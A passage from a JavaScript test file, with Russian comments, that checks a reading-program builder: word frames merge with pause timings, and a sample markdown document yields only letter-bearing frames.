    expect(w.map((x) => x.text)).toEqual(['(1) первый', 'кадр']);
    expect(w[0].pauseAfter).toBeCloseTo(1.3); // words[0] после склейки
  });
});

describe('sample document', () => {
  it('only emits reading frames containing a letter', () => {
    const doc = new URL('../../examples/reading.md', import.meta.url);
    const p = buildReadingProgram(readFileSync(doc, 'utf8'));
    const words = p.sections.flatMap((s) => s.blocks)
      .flatMap((b) => (b.kind === 'words' ? b.words : []));
    const letterless = words.filter((w) => !/\p{L}/u.test(w.text)).map((w) => w.text);
    expect(letterless).toEqual([]);
    expect(words.length).toBeGreaterThan(100); // документ действительно разобран
  });
});
